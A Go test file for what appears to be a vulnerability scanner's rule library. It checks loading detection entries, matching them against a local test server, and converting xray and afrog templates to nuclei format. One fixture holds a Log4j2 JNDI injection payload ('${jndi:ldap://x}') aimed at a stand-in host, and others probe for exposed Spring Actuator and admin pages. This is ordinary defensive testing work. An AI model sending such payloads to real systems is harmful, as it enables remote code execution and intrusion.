package vdb

import (
	"context"
	"fmt"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func TestLoadJSONAndYAML(t *testing.T) {
	dir := t.TempDir()
	jsonBody := `[
	  {"id":"weak-login","name":"管理后台默认口令","severity":"高危","cve":"","match":{"path":["/admin"],"status":[200],"body_contains":["后台管理"]},"remediation":"改默认口令"}
	]`
	if err := os.WriteFile(filepath.Join(dir, "own.json"), []byte(jsonBody), 0o644); err != nil {
		t.Fatal(err)
	}
	yamlBody := `
entries:
  - id: spring-actuator
    name: Spring Actuator 暴露
    severity: medium
    match:
      path: ["/actuator/env"]
      status: [200]
      body_regex: ["\"propertySources\""]
    references:
      - https://example.com/actuator
`
	if err := os.WriteFile(filepath.Join(dir, "third.yaml"), []byte(yamlBody), 0o644); err != nil {
		t.Fatal(err)
	}
	lib := LoadDirs([]string{dir})
	if len(lib.Warnings) > 0 {
		t.Logf("warnings: %v", lib.Warnings)
	}
	if len(lib.Entries) != 2 {
		t.Fatalf("期望 2 条，实际 %d：%+v", len(lib.Entries), lib.Entries)
	}
	for _, e := range lib.Entries {
		if e.Severity == "" || e.CVSS == 0 {
			t.Fatalf("条目未归一化：%+v", e)
		}
	}
}

func TestLoadRejectsInvalid(t *testing.T) {
	dir := t.TempDir()
	bad := `[{"id":"no-match","name":"没有条件"}]`
	if err := os.WriteFile(filepath.Join(dir, "bad.json"), []byte(bad), 0o644); err != nil {
		t.Fatal(err)
	}
	lib := LoadDirs([]string{dir})
	if len(lib.Entries) != 0 {
		t.Fatalf("应当拒绝无条件条目，实际 %d", len(lib.Entries))
	}
	if len(lib.Warnings) == 0 {
		t.Fatal("应当给出警告")
	}
}

func TestMatchAgainstServer(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/actuator/env":
			w.Header().Set("Content-Type", "application/json")
			fmt.Fprint(w, `{"propertySources":[{"name":"systemEnvironment"}]}`)
		case "/admin":
			w.WriteHeader(200)
			fmt.Fprint(w, `<html><title>后台管理</title><body>后台管理 登录</body></html>`)
		default:
			w.WriteHeader(404)
			fmt.Fprint(w, "not found")
		}
	}))
	defer srv.Close()

	lib := &Library{Entries: []Entry{
		{ID: "actuator", Name: "Actuator", Severity: "中危",
			Match: Match{Path: []string{"/actuator/env"}, Status: []int{200}, BodyRegex: []string{`"propertySources"`}}},
		{ID: "admin", Name: "后台默认页", Severity: "高危",
			Match: Match{Path: []string{"/admin"}, Status: []int{200}, TitleRegex: []string{"后台管理"}}},
		{ID: "miss", Name: "不应命中", Severity: "低危",
			Match: Match{Path: []string{"/nope"}, Status: []int{200}}},
	}}
	for i := range lib.Entries {
		if err := lib.Entries[i].Validate(); err != nil {
			t.Fatalf("条目校验失败：%v", err)
		}
	}
	m := Compile(lib)
	hits := m.Run(context.Background(), srv.URL, 5*time.Second, nil, 100)
	if len(hits) != 2 {
		t.Fatalf("期望命中 2 条，实际 %d：%+v", len(hits), hits)
	}
	for _, h := range hits {
		if len(h.Evidence) == 0 || h.Request == "" || h.Response == "" {
			t.Fatalf("命中缺少证据：%+v", h)
		}
		if !strings.Contains(h.URL, "http") {
			t.Fatalf("URL 异常：%s", h.URL)
		}
	}
}

func TestConvertXrayAndAfrog(t *testing.T) {
	src := t.TempDir()
	out := t.TempDir()

	xray := `
name: poc-yaml-spring-actuator
transport: http
rules:
  r0:
    request:
      method: GET
      path: /actuator/env
    expression: response.status == 200 && response.body.bcontains(b"propertySources")
expression: r0()
`
	afrog := `
id: afrog-cve-2021-44228
info:
  name: Log4j2 RCE
  severity: critical
  reference:
    - https://example.com/log4j
rule:
  r0:
    request:
      method: POST
      path: /api/login
      headers:
        Content-Type: application/json
      body: '{"u":"${jndi:ldap://x}"}'
    expression: response.status == 200 && response.body.bmatches(b"Exception|error")
`
	if err := os.WriteFile(filepath.Join(src, "xray.yaml"), []byte(xray), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(src, "afrog.yaml"), []byte(afrog), 0o644); err != nil {
		t.Fatal(err)
	}
	// 已经是 nuclei 的模板应原样拷贝
	nuc := `
id: CVE-2021-44228
info:
  name: log4j
  severity: critical
http:
  - method: GET
    path:
      - "{{BaseURL}}/"
    matchers:
      - type: word
        words: ["root"]
`
	if err := os.WriteFile(filepath.Join(src, "nuclei.yaml"), []byte(nuc), 0o644); err != nil {
		t.Fatal(err)
	}
	// 无法翻译的应进 skipped
	bad := `
name: no-expression
rules:
  r0:
    request:
      method: GET
      path: /x
    expression: response.status == 200
`
	if err := os.WriteFile(filepath.Join(src, "bad.yaml"), []byte(bad), 0o644); err != nil {
		t.Fatal(err)
	}

	res := ImportPaths([]string{src}, out)
	if res.Nuclei != 1 {
		t.Fatalf("nuclei 直通期望 1，实际 %d（skipped: %v）", res.Nuclei, res.Skipped)
	}
	if res.Converted != 2 {
		t.Fatalf("转换期望 2，实际 %d（skipped: %v）", res.Converted, res.Skipped)
	}
	files, _ := filepath.Glob(filepath.Join(out, "*.yaml"))
	if len(files) != 3 {
		t.Fatalf("落盘期望 3，实际 %d：%v", len(files), files)
	}
	for _, f := range files {
		body, _ := os.ReadFile(f)
		if !strings.Contains(string(body), "id:") {
			t.Fatalf("%s 不是合法模板：%s", f, body)
		}
	}
}
